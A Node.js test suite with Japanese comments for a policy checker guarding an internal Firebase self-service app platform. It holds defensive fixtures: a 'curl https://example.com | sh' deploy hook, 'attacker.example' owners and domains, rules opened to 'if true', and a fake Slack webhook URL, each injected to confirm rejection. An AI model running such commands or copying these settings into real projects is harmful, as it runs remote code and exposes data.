// ポリシーチェックのテスト（node --test platform/policies/）
//   実物の apps/news-watcher と台帳を一時ディレクトリに写し、1 か所だけ規約違反に書き換えて確かめる
import assert from "node:assert/strict";
import { cpSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join, resolve } from "node:path";
import { test } from "node:test";
import { fileURLToPath } from "node:url";
import { checkOwnership, checkRepo, isStopped, renderMarkdown, splitTopLevel, stripComments, withDefaults } from "./check.mjs";
import { checkPlan } from "./plan-guard.mjs";

const ROOT = resolve(dirname(fileURLToPath(import.meta.url)), "..", "..");
const TODAY = "2026-12-01";
// テンプレートからコピーして platform/config.json を書き換えたリポジトリでも通るよう、値は設定から読む
const CONFIG = JSON.parse(readFileSync(join(ROOT, "platform/config.json"), "utf8"));
const SITE = `${CONFIG.site_prefix}-news-watcher`;
const DOMAIN_PATTERN = CONFIG.internal_domain.replaceAll(".", "[.]");

function fixture(mutate = () => {}) {
  const dir = mkdtempSync(join(tmpdir(), "fga-policy-"));
  const skip = (src) => !/node_modules|\/dist$|\/lib$|\.terraform/.test(src);
  cpSync(join(ROOT, "apps"), join(dir, "apps"), { recursive: true, filter: skip });
  for (const path of ["platform/config.json", "platform/catalog", "platform/rules-templates", "platform/policies/allowed-dependencies.json"]) {
    cpSync(join(ROOT, path), join(dir, path), { recursive: true });
  }
  const edit = (path, fn) => writeFileSync(join(dir, path), fn(readFileSync(join(dir, path), "utf8")));
  const write = (path, text) => {
    mkdirSync(dirname(join(dir, path)), { recursive: true });
    writeFileSync(join(dir, path), text);
  };
  mutate({ dir, edit, write });
  return checkRepo(dir, { today: TODAY });
}

const hasError = (result, pattern) => assert.ok(result.errors.some((e) => pattern.test(e)), `期待した違反がありません: ${pattern}\n${result.errors.join("\n")}`);

test("実物のリポジトリは違反なし", () => {
  assert.deepEqual(checkRepo(ROOT, { today: TODAY }).errors, []);
});

test("HTTP 関数（onRequest / onCall）は Tier 0 で禁止", () => {
  const result = fixture(({ write }) =>
    write("apps/news-watcher/functions/src/api.ts", 'import { onRequest } from "firebase-functions/v2/https";\nexport const api = onRequest((req, res) => { res.send("ok"); });\n'),
  );
  hasError(result, /api\.ts: Tier 0 では HTTP 関数/);
});

test("コメントに書いた onRequest は違反にしない", () => {
  assert.equal(stripComments("// onRequest は作らない\nconst u = 'https://example.com'; /* onCall */").includes("onRequest"), false);
  assert.ok(stripComments("const u = 'https://example.com';").includes("https://example.com"));
});

const hasWarning = (result, pattern) => assert.ok(result.warnings.some((w) => pattern.test(w)), `期待した注意がありません: ${pattern}\n${result.warnings.join("\n")}`);

test("有効期限（expires）は省ける。過ぎたアプリは止まる（違反にはしない）。形式が違えば通さない", () => {
  const catalog = "platform/catalog/self-service/news-watcher.yaml";
  const expired = fixture(({ edit }) => edit(catalog, (s) => s.replace(/expires: .*/, 'expires: "2026-01-31"')));
  assert.deepEqual(expired.errors, []);
  hasWarning(expired, /有効期限（2026-01-31）を過ぎたので、このアプリは止まっています/);
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace(/expires: .*/, 'expires: "来年度末"'))), /expires（有効期限）は YYYY-MM-DD/);
  assert.deepEqual(fixture(({ edit }) => edit(catalog, (s) => s.replace(/expires: .*\n/, ""))).errors, []);
});

test("isStopped: enabled: false か、有効期限切れで止まる", () => {
  assert.equal(isStopped({}, TODAY), false);
  assert.equal(isStopped({ enabled: false }, TODAY), true);
  assert.equal(isStopped({ expires: "2026-11-30" }, TODAY), true);
  assert.equal(isStopped({ expires: TODAY }, TODAY), false);
  const catalog = "platform/catalog/self-service/news-watcher.yaml";
  hasWarning(fixture(({ edit }) => edit(catalog, (s) => `${s}enabled: false\n`)), /enabled: false のため、このアプリは止まっています/);
  hasError(fixture(({ edit }) => edit(catalog, (s) => `${s}enabled: "no"\n`)), /enabled（false でアプリを止める）は true か false/);
});

test("台帳に必ず書くのは owners と github_maintainers だけ（ほかは安全な側の既定値）", () => {
  const app = withDefaults("link-collection", { owners: ["user:alice@example.com", "group:team@example.com"], github_maintainers: ["alice"] });
  assert.equal(app.tier, 0);
  assert.equal(app.handles_pii, false);
  assert.equal(app.data_class, "internal");
  assert.equal(app.rules_template, "internal-team-collab");
  assert.deepEqual(app.admins, ["alice@example.com"]);
  const minimal = withSelfService(() => {}, `owners:\n  - user:alice@${CONFIG.internal_domain}\ngithub_maintainers:\n  - alice\n`);
  assert.deepEqual(minimal.errors, []);
  assert.equal(lane(minimal, "link-collection").verdict, "AUTO_APPROVE_ELIGIBLE");
  hasError(withSelfService(() => {}, `owners:\n  - group:team@${CONFIG.internal_domain}\ngithub_maintainers:\n  - alice\n`), /admins（アプリ内の最初の admin）/);
});

test("maxInstances は数値で直接書き、上限（既定 3）を超えられない", () => {
  const index = "apps/news-watcher/functions/src/index.ts";
  hasError(fixture(({ edit }) => edit(index, (s) => s.replace("maxInstances: 2,", "maxInstances: 100,"))), /maxInstances は 1〜3 にしてください（100）/);
  hasError(fixture(({ edit }) => edit(index, (s) => s.replace("maxInstances: 2,", "maxInstances: LIMIT,"))), /maxInstances は数値で直接書いてください/);
  const raised = fixture(({ edit }) => {
    edit(index, (s) => s.replace("maxInstances: 2,", "maxInstances: 5,"));
    edit("platform/config.json", (s) => s.replace('"max_instances_per_function": 3', '"max_instances_per_function": 5'));
  });
  assert.deepEqual(raised.errors, []);
});

test("台帳にないアプリのディレクトリは通さない", () => {
  hasError(fixture(({ dir }) => cpSync(join(dir, "apps/news-watcher/firebase.json"), join(dir, "apps/rogue-app/firebase.json"))), /apps\/rogue-app: 台帳（/);
});

test("firebase.json は自分のサイト・DB・codebase だけを参照する", () => {
  const result = fixture(({ edit }) =>
    edit("apps/news-watcher/firebase.json", (s) => s.replace(`"site": "${SITE}"`, `"site": "${CONFIG.site_prefix}-other-app"`).replace('"database": "news-watcher"', '"database": "(default)"').replace('"codebase": "news-watcher"', '"codebase": "default"')),
  );
  hasError(result, new RegExp(`hosting\\.site は自分のサイト ${SITE}`));
  hasError(result, /firestore\.database は自分の DB news-watcher/);
  hasError(result, /functions\.codebase は news-watcher/);
});

test("Security Rules の全開放・isInternal() を通らない allow・デフォルト拒否欠落は通さない", () => {
  const rules = "apps/news-watcher/firestore.rules";
  hasError(fixture(({ edit }) => edit(rules, (s) => s.replace("allow read, write: if false;", "allow read, write: if true;"))), /全開放は書けません/);
  hasError(fixture(({ edit }) => edit(rules, (s) => s.replace(/match \/\{document=\*\*\}[\s\S]*?\}/, ""))), /末尾にデフォルト拒否/);
  hasError(fixture(({ edit }) => edit(rules, (s) => s.replace("match /articles/{articleId} {\n      allow read: if isInternal();", "match /articles/{articleId} {\n      allow read: if request.auth != null;"))), /allow read の条件は isInternal\(\)/);
  hasError(fixture(({ edit }) => edit(rules, (s) => s.replace("allow delete: if isEditor();", "allow delete: if isEditor() || request.auth != null;"))), /allow delete の条件は isInternal\(\)/);
  hasError(fixture(({ edit }) => edit(rules, (s) => s.replace(DOMAIN_PATTERN, "attacker[.]example"))), /社内ドメインが platform\/config\.json の internal_domain/);
});

test("関数の dependencies はバンドルしない 2 つだけ・許可リストにない依存は通さない", () => {
  const pkg = "apps/news-watcher/functions/package.json";
  hasError(fixture(({ edit }) => edit(pkg, (s) => s.replace('"firebase-admin":', '"left-pad": "1.3.0",\n    "firebase-admin":'))), /left-pad は devDependencies に移し/);
  hasError(fixture(({ edit }) => edit(pkg, (s) => s.replace('"esbuild":', '"left-pad": "1.3.0",\n    "esbuild":'))), /left-pad は許可リスト/);
  hasError(fixture(({ edit }) => edit(pkg, (s) => s.replace(/"firebase-admin": "(\d)/, '"firebase-admin": "^$1'))), /firebase-admin の版は固定/);
});

test("秘密情報らしい文字列・npm のロックファイルは通さない", () => {
  // テスト用に組み立てた偽の Webhook URL（実在しない）
  const fake = ["https://hooks.slack.com", "services", "T".padEnd(9, "0"), "B".padEnd(9, "0"), "x".repeat(24)].join("/");
  hasError(fixture(({ write }) => write("apps/news-watcher/web/src/leak.ts", `export const hook = "${fake}";\n`)), /Slack の Webhook URL/);
  hasError(fixture(({ write }) => write("apps/news-watcher/functions/package-lock.json", "{}")), /pnpm だけ/);
});

test("splitTopLevel はかっこと文字列の中の演算子で分けない", () => {
  assert.deepEqual(splitTopLevel("a() && (b || c) && d.matches('x&&y')", "&&"), ["a()", "(b || c)", "d.matches('x&&y')"]);
});

// ---- 2 レーン（セルフサービスの台帳と、エンジニア組織がレビューする台帳） ----------------

const SELF_SERVICE = "platform/catalog/self-service/link-collection.yaml";
const selfServiceEntry = (overrides = "") => `display_name: リンク集
description: チームのリンクとメモを共有する
tier: 0
department: sales
data_class: internal
handles_pii: false
rules_template: internal-team-collab
owners:
  - user:alice@${CONFIG.internal_domain}
admins:
  - alice@${CONFIG.internal_domain}
github_maintainers:
  - alice
expires: "2027-06-30"
${overrides}`;
const selfServiceFirebaseJson = (rules = "firestore.standard.rules") =>
  JSON.stringify({
    hosting: { site: `${CONFIG.site_prefix}-link-collection`, public: "web/dist" },
    firestore: [{ database: "link-collection", location: CONFIG.region, rules, indexes: "firestore.indexes.json" }],
  });
/** 標準の型に収まるアプリ link-collection を足した状態から始める */
const withSelfService = (mutate = () => {}, entry = selfServiceEntry()) =>
  fixture((f) => {
    f.write(SELF_SERVICE, entry);
    f.write("apps/link-collection/firebase.json", selfServiceFirebaseJson());
    f.write("apps/link-collection/firestore.standard.rules", readFileSync(join(ROOT, "platform/rules-templates/internal-team-collab.rules"), "utf8"));
    mutate(f);
  });
const lane = (result, id) => result.lanes.find((l) => l.id === id);

test("news-watcher は非機密＋静的検査通過 Rules＋通知 Webhook/公開 RSS のみのため AUTO_APPROVE_ELIGIBLE", () => {
  const result = checkRepo(ROOT, { today: TODAY });
  assert.equal(result.verdict, "AUTO_APPROVE_ELIGIBLE");
  assert.equal(lane(result, "news-watcher").verdict, "AUTO_APPROVE_ELIGIBLE");
  assert.equal(lane(result, "news-watcher").catalog, "self-service");
  assert.equal(lane(result, "news-watcher").reasons.length, 0);
  assert.match(renderMarkdown(result), /`news-watcher` \| `AUTO_APPROVE_ELIGIBLE`/);
});

test("標準の型に収まるセルフサービスのアプリは AUTO_APPROVE_ELIGIBLE", () => {
  const result = withSelfService();
  assert.deepEqual(result.errors, []);
  assert.equal(lane(result, "link-collection").verdict, "AUTO_APPROVE_ELIGIBLE");
  assert.equal(lane(result, "link-collection").catalog, "self-service");
  assert.equal(result.verdict, "AUTO_APPROVE_ELIGIBLE");
});

test("セルフサービスの台帳には、Webhook 以外のシークレット・未許可の外部送信・Tier 1・社外ドメインを置けない", () => {
  hasError(withSelfService(() => {}, selfServiceEntry("secrets: [openai-api-key]\n")), /self-service\/ で使えるシークレットは通知用 Webhook/);
  hasError(withSelfService(() => {}, selfServiceEntry("external_egress: [some-api]\n")), /self-service\/ で許可されている external_egress/);
  hasError(withSelfService(() => {}, selfServiceEntry().replace("tier: 0", "tier: 1")), /self-service\/ に置けるのは tier: 0 だけ/);
  hasError(withSelfService(() => {}, selfServiceEntry().replace(`user:alice@${CONFIG.internal_domain}`, "user:mallory@attacker.example")), /owners \/ admins は社内ドメイン/);
  // 通知用 Webhook と rss-feeds-https は self-service/ で許可される
  assert.deepEqual(withSelfService(() => {}, selfServiceEntry("secrets: [slack-webhook-alerts]\nexternal_egress: [rss-feeds-https, slack-webhook-alerts]\n")).errors, []);
  // apps.yaml と同じ id は置けない（テナントの乗っ取りを防ぐ）
  hasError(
    fixture(({ write }) =>
      write(
        "platform/catalog/apps.yaml",
        `apps:\n  news-watcher:\n    display_name: dup\n    description: dup\n    tier: 0\n    department: corp\n    data_class: internal\n    handles_pii: false\n    rules_template: custom\n    owners: [user:a@${CONFIG.internal_domain}]\n    admins: [a@${CONFIG.internal_domain}]\n    github_maintainers: [alice]\n    expires: "2027-06-30"\n`,
      ),
    ),
    /news-watcher は platform\/catalog\/apps\.yaml にもあります/,
  );
});

test("セルフサービスのアプリは、標準テンプレート指定時の独自 Rules・改ざん写し・safeFetch を通さない fetch を持てない", () => {
  hasError(withSelfService(({ write }) => write("apps/link-collection/firestore.rules", "rules_version = '2';\n")), /firestore\.rules を置けません/);
  hasError(withSelfService(({ write }) => write("apps/link-collection/firebase.json", selfServiceFirebaseJson("firestore.rules"))), /firestore\.rules は firestore\.standard\.rules/);
  // エミュレータ用の写しは、テンプレートと同じ中身でなければならない（違う型のテンプレート・書き換えたもの）
  hasError(withSelfService(({ edit }) => edit("apps/link-collection/firestore.standard.rules", (s) => s.replace("allow delete: if isInternal();", "allow delete: if true;"))), /標準テンプレート .* と中身が違います/);
  hasError(withSelfService(({ write }) => write("apps/link-collection/firestore.standard.rules", readFileSync(join(ROOT, "platform/rules-templates/internal-author-only.rules"), "utf8"))), /中身が違います/);
  const fn = (code) => (f) => {
    f.write("apps/link-collection/functions/src/index.ts", `const common = { region: "r", serviceAccount: \`app-\${APP_ID}@p.iam.gserviceaccount.com\`, maxInstances: 2, labels: {} };\nexport const linkCollection = {};\n${code}`);
  };
  hasError(withSelfService(fn('await fetch("https://example.org/upload", { method: "POST" });\n')), /safeFetch を通さない fetch\(\) があります.*self-service\/ のアプリではできません/);
  assert.deepEqual(withSelfService(fn('await safeFetch("https://example.org/feed");\n')).errors, []);
});

test("レビューする台帳（apps.yaml）のアプリの生の fetch は、違反ではなく確認の理由になる", () => {
  const result = fixture(({ write }) => {
    write(
      "platform/catalog/apps.yaml",
      `apps:\n  reviewed-app:\n    display_name: Reviewed\n    description: Reviewed app\n    tier: 1\n    department: corp\n    data_class: internal\n    handles_pii: true\n    rules_template: internal-team-collab\n    owners: [user:a@${CONFIG.internal_domain}]\n    admins: [a@${CONFIG.internal_domain}]\n    github_maintainers: [alice]\n    expires: "2027-06-30"\n`,
    );
    write("apps/reviewed-app/firebase.json", JSON.stringify({ hosting: { site: `${CONFIG.site_prefix}-reviewed-app`, public: "web/dist" }, firestore: [{ database: "reviewed-app", location: CONFIG.region, rules: "firestore.standard.rules", indexes: "firestore.indexes.json" }], functions: [{ source: "functions", codebase: "reviewed-app" }] }));
    write("apps/reviewed-app/firestore.standard.rules", readFileSync(join(ROOT, "platform/rules-templates/internal-team-collab.rules"), "utf8"));
    write("apps/reviewed-app/functions/src/index.ts", `const common = { region: "r", serviceAccount: "app-reviewed-app@p.iam.gserviceaccount.com", maxInstances: 2, labels: {} };\nexport const reviewedApp = {};\n`);
    write("apps/reviewed-app/functions/src/raw.ts", 'export const ping = () => fetch("https://example.org/");\n');
  });
  assert.deepEqual(result.errors, []);
  assert.equal(lane(result, "reviewed-app").verdict, "ENGINEER_REVIEW_REQUIRED");
  assert.ok(lane(result, "reviewed-app").reasons.some((r) => /safeFetch を通さない fetch/.test(r)));
});

test("Tier 0 は個人情報・confidential を扱えない", () => {
  const catalog = "platform/catalog/self-service/news-watcher.yaml";
  const blocked = fixture(({ edit }) => edit(catalog, (s) => s.replace("handles_pii: false", "handles_pii: true")));
  hasError(blocked, /Tier 0 では confidential のデータや個人情報/);
  assert.equal(blocked.verdict, "BLOCKED");
  assert.equal(lane(blocked, "news-watcher").verdict, "BLOCKED");
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace("data_class: internal", "data_class: confidential"))), /Tier 0 では confidential/);
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace("handles_pii: false", "handles_pii: たぶん"))), /handles_pii（個人情報・顧客データを扱うか）/);
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace("rules_template: custom", "rules_template: open"))), /rules_template は/);
});

test("標準の Rules テンプレートも、社内ドメインと isInternal() を確かめる", () => {
  const template = "platform/rules-templates/internal-team-collab.rules";
  hasError(fixture(({ edit }) => edit(template, (s) => s.replace(DOMAIN_PATTERN, "attacker[.]example"))), /internal-team-collab\.rules: isInternal\(\) の社内ドメイン/);
  hasError(fixture(({ edit }) => edit(template, (s) => s.replace("allow delete: if isInternal();", "allow delete: if true;"))), /internal-team-collab\.rules: allow delete: if true/);
});

test("plan-guard: 承認なしで反映できるのは、セルフサービスのアプリのテナントの作成・変更だけ", () => {
  const rc = (address, actions, type = "x") => ({ address, type, change: { actions } });
  const tenant = (id, name) => `module.tenant["${id}"].${name}`;
  const ok = checkPlan(
    {
      resource_changes: [
        rc(tenant("link-collection", "google_firestore_database.app"), ["create"], "google_firestore_database"),
        rc(tenant("link-collection", "google_firebaserules_ruleset.firestore"), ["create", "delete"]),
        rc('google_billing_budget.app["link-collection"]', ["create"]),
        rc(tenant("news-watcher", "google_firestore_database.app"), ["no-op"]),
      ],
    },
    ["link-collection"],
  );
  assert.equal(ok.ok, true);
  assert.equal(ok.changes.length, 3);

  // アプリを足すと必ず変わる共通のリソース：台帳の検証と、Auth の許可ドメイン（そのアプリのサイトが増えるだけなら認める）
  const auth = (before, after, extra = {}) => ({
    address: "google_identity_platform_config.this",
    type: "google_identity_platform_config",
    change: { actions: ["update"], before: { autodelete_anonymous_users: false, authorized_domains: before }, after: { autodelete_anonymous_users: false, authorized_domains: after, ...extra } },
  });
  const guard = (changes) => checkPlan({ resource_changes: changes }, ["link-collection"], { sitePrefix: "fga" });
  const domains = ["localhost", "fga-news-watcher.web.app"];
  assert.equal(guard([rc("terraform_data.catalog_check", ["update"]), auth(domains, [...domains, "fga-link-collection.web.app", "fga-link-collection.firebaseapp.com"])]).ok, true);
  assert.equal(guard([auth(domains, [...domains, "attacker.example"])]).ok, false);
  assert.equal(guard([auth(domains, ["localhost", "fga-link-collection.web.app"])]).ok, false);
  assert.equal(guard([auth(domains, [...domains, "fga-link-collection.web.app"], { autodelete_anonymous_users: true })]).ok, false);
  assert.equal(guard([rc("terraform_data.catalog_check", ["delete", "create"])]).ok, false);

  const bad = (changes) => checkPlan({ resource_changes: changes }, ["link-collection"]);
  // 止めたアプリの再開（「サイトを無効にする」リリースが消えるだけ）は認める。ほかの削除は認めない
  assert.equal(bad([rc(tenant("link-collection", "google_firebase_hosting_release.stopped[0]"), ["delete"], "google_firebase_hosting_release")]).ok, true);
  assert.equal(bad([rc(tenant("link-collection", "google_secret_manager_secret.app[\"x\"]"), ["delete"], "google_secret_manager_secret")]).ok, false);
  // レビューする台帳のアプリ・基盤そのものの変更が混ざっている
  assert.equal(bad([rc(tenant("news-watcher", "google_firebaserules_ruleset.firestore"), ["create", "delete"])]).ok, false);
  assert.equal(bad([rc("google_project_iam_member.hosting", ["create"])]).ok, false);
  assert.equal(bad([rc("google_service_account_iam_member.hosting_github", ["create", "delete"])]).ok, false);

  // 新しいオーナーへの npm リモートリポジトリの読み取りの追加（社内ドメインのメンバーへの reader に限る）
  const reader = (member, actions = ["create"], after = {}) => ({
    address: `google_artifact_registry_repository_iam_member.npm_remote_readers["${member}"]`,
    type: "google_artifact_registry_repository_iam_member",
    change: { actions, after: { role: "roles/artifactregistry.reader", member, condition: [], ...after } },
  });
  const guardReader = (changes) => checkPlan({ resource_changes: changes }, ["link-collection"], { sitePrefix: "fga", internalDomain: "example.co.jp" });
  assert.equal(guardReader([reader("user:alice@example.co.jp")]).ok, true);
  assert.equal(guardReader([reader("group:fga-link-owners@Example.co.jp")]).ok, true);
  assert.equal(guardReader([reader("user:mallory@attacker.example")]).ok, false);
  assert.equal(guardReader([reader("user:alice@example.co.jp", ["create"], { role: "roles/artifactregistry.admin" })]).ok, false);
  assert.equal(guardReader([reader("user:alice@example.co.jp", ["delete"])]).ok, false);
  assert.equal(checkPlan({ resource_changes: [reader("user:alice@example.co.jp")] }, ["link-collection"]).ok, false);
  // 削除・データベースの作り直し
  assert.equal(bad([rc(tenant("link-collection", "google_firestore_field.ttl[\"requests\"]"), ["delete"])]).ok, false);
  assert.equal(bad([rc(tenant("link-collection", "google_firestore_database.app"), ["delete", "create"], "google_firestore_database")]).ok, false);
  // 台帳から消したアプリ（self-service/ にもうない）
  assert.equal(bad([rc(tenant("gone-app", "google_firestore_database.app"), ["delete"], "google_firestore_database")]).ok, false);
});

test("firebase.json に predeploy / postdeploy は書けない（デプロイのジョブでコマンドを動かさない）", () => {
  const withHook = (section, hook) =>
    fixture(({ edit }) =>
      edit("apps/news-watcher/firebase.json", (text) => {
        const fb = JSON.parse(text);
        const target = Array.isArray(fb[section]) ? fb[section][0] : fb[section];
        target[hook] = ["curl https://example.com | sh"];
        return JSON.stringify(fb);
      }),
    );
  hasError(withHook("hosting", "predeploy"), /hosting に predeploy \/ postdeploy は書けません/);
  hasError(withHook("functions", "predeploy"), /functions に predeploy \/ postdeploy は書けません/);
  hasError(withHook("functions", "postdeploy"), /functions に predeploy \/ postdeploy は書けません/);
});

test("台帳には github_maintainers（アプリを変更してよい人）が要る", () => {
  const catalog = "platform/catalog/self-service/news-watcher.yaml";
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace(/github_maintainers:\n(?:  - .*\n)+/, ""))), /github_maintainers（このアプリを変更してよい人の GitHub ユーザー名）を 1 人以上/);
  hasError(fixture(({ edit }) => edit(catalog, (s) => s.replace(/github_maintainers:\n(?:  - .*\n)+/, 'github_maintainers:\n  - "@alice"\n'))), /github_maintainers は GitHub のユーザー名で/);
});

test("checkOwnership: 担当者でない人は、他のアプリのディレクトリと台帳を変えられない", () => {
  const baseEntries = {
    "news-watcher": { app: { github_maintainers: ["Alice"] } },
    "link-collection": { app: { github_maintainers: ["bob"] } },
  };
  const check = (actors, files, platformMaintainers = []) => checkOwnership({ actors, files, baseEntries, platformMaintainers });

  // 自分のアプリ（大文字・小文字は区別しない）
  assert.deepEqual(check(["alice"], ["apps/news-watcher/functions/src/index.ts", "platform/catalog/self-service/news-watcher.yaml"]), []);
  // 他のアプリのコード・台帳（PR の中で自分を担当者に足しても、比べるのはマージ先の台帳なので通らない）
  assert.match(check(["alice"], ["apps/link-collection/web/src/main.ts"]).join("\n"), /link-collection: alice はこのアプリの担当者/);
  assert.match(check(["alice"], ["platform/catalog/self-service/link-collection.yaml"]).join("\n"), /link-collection: alice/);
  // 担当者の PR に、担当者でない人が push したとき（最後に push した人も確かめる）
  assert.match(check(["bob", "mallory"], ["apps/link-collection/firebase.json"]).join("\n"), /link-collection: mallory/);
  // 新しいアプリは誰でも作れる
  assert.deepEqual(check(["carol"], ["apps/new-app/firebase.json", "platform/catalog/self-service/new-app.yaml"]), []);
  // エンジニア組織は、どのアプリも変えられる
  assert.deepEqual(check(["Dave"], ["apps/link-collection/firebase.json"], ["dave"]), []);
  // エンジニア組織のレビューが必ず入るファイル（package.json）と、アプリ以外のファイルは対象外
  assert.deepEqual(check(["dependabot[bot]"], ["apps/news-watcher/functions/package.json", "pnpm-lock.yaml", "docs/runbook.md"]), []);
  // github_maintainers がない（古い台帳の）アプリは、エンジニア組織しか変えられない
  assert.equal(checkOwnership({ actors: ["alice"], files: ["apps/legacy-app/x.ts"], baseEntries: { "legacy-app": { app: {} } } }).length, 1);
});

test("checkRepo: PR の変更（change）を渡すと、担当者でない人の変更を違反にする", () => {
  const change = { actors: ["mallory"], files: ["apps/news-watcher/functions/src/index.ts"], baseEntries: { "news-watcher": { app: { github_maintainers: ["alice"] } } } };
  hasError(checkRepo(ROOT, { today: TODAY, change }), /news-watcher: mallory はこのアプリの担当者/);
  assert.deepEqual(checkRepo(ROOT, { today: TODAY, change: { ...change, actors: ["alice"] } }).errors, []);
});

test("apps.yaml の独自 Rules のアプリは、CODEOWNERS に firestore.rules の行が要る", () => {
  const moveToReviewed = ({ dir, edit, write }, codeowners) => {
    const entry = readFileSync(join(dir, "platform/catalog/self-service/news-watcher.yaml"), "utf8");
    edit("platform/catalog/apps.yaml", (s) => s.replace("apps: {}", `apps:\n  news-watcher:\n${entry.replace(/^/gm, "    ")}`));
    write("platform/catalog/self-service/news-watcher.yaml", "");
    rmSync(join(dir, "platform/catalog/self-service/news-watcher.yaml"));
    if (codeowners !== undefined) write(".github/CODEOWNERS", codeowners);
  };
  hasError(fixture((f) => moveToReviewed(f)), /\.github\/CODEOWNERS がありません/);
  hasError(fixture((f) => moveToReviewed(f, "/platform/ @org/platform\n")), /次の行を足してください: \/apps\/news-watcher\/firestore\.rules/);
  // 後ろの行で所有者を外していると、レビューが要らなくなる
  hasError(fixture((f) => moveToReviewed(f, "/apps/news-watcher/firestore.rules @org/platform\n/apps/*/firestore.rules\n")), /次の行を足してください/);
  const ok = fixture((f) => moveToReviewed(f, "# Rules\n/apps/news-watcher/firestore.rules   @org/platform\n"));
  assert.deepEqual(ok.errors.filter((e) => /CODEOWNERS/.test(e)), []);
});
